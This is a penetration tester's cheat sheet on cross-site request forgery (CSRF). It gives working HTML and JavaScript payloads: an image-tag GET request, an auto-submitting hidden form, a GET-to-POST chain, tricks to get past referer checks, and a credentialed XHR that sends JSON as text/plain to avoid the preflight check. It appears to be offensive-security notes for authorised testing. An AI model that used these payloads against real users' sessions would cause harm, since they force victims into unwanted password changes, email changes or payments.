# CSRF

- Cross Site Request Forgery
- Forces victim into executing an unwanted action
  - Changing email address
  - Changing password
  - Making a payment 
  - etc
  - Injecting XSS into an app
    - Can often use CSRF to turn a Self XSS into an XSS that can be exploited 
- GET or POST
- Burp PoC

```
<img src="http://victim.com/action?value=CSRF">
```

```
<form action="http://victom.com/action" enctype="text/plain" method="POST">
<input name="param1" type="hidden" value="CSRF" />
<input type="submit" value="Submit Request" />
</form>
```
If you want to chain a GET CSRF and a POST CSRF in the same request you can do something like the following where CSRFGET is replaced with the GET request action you want to do. 

```  
  <img src="CSRFGET" onerror="document.forms[0].submit()";></img>
```
**Ignoring referer**

Add the following the HTML

`<meta name="referrer" content="never">`

**Broken Referer check **

Add the following to the Script block in the HTML if the referer is just checking that the domain name is part of the referer header:

```
	history.pushState("", "", "/?DOMAINNAME")
```


## JSON

- Often stops CSRF from occuring due to browser protections
- trailing equals sign breaks the JSON
- Also the OPTIONS preflight when trying an XHR
  - Can be bypassed if the remote app doesn't validate the content type:

```
<html><script>
function jsonreq() {
var xmlhttp = new XMLHttpRequest();
xmlhttp.withCredentials = true;
xmlhttp.open("POST","http://blah.com", true);
xmlhttp.setRequestHeader("Content-Type","text/plain");
xmlhttp.send(JSON.stringify({"test":"X"}));
}
jsonreq();
</script></html>
```

- Exploitation will depend on the JSON parser 

### Burp Tips

* Can click the options button to include things like auto posting form, change it to multi part etc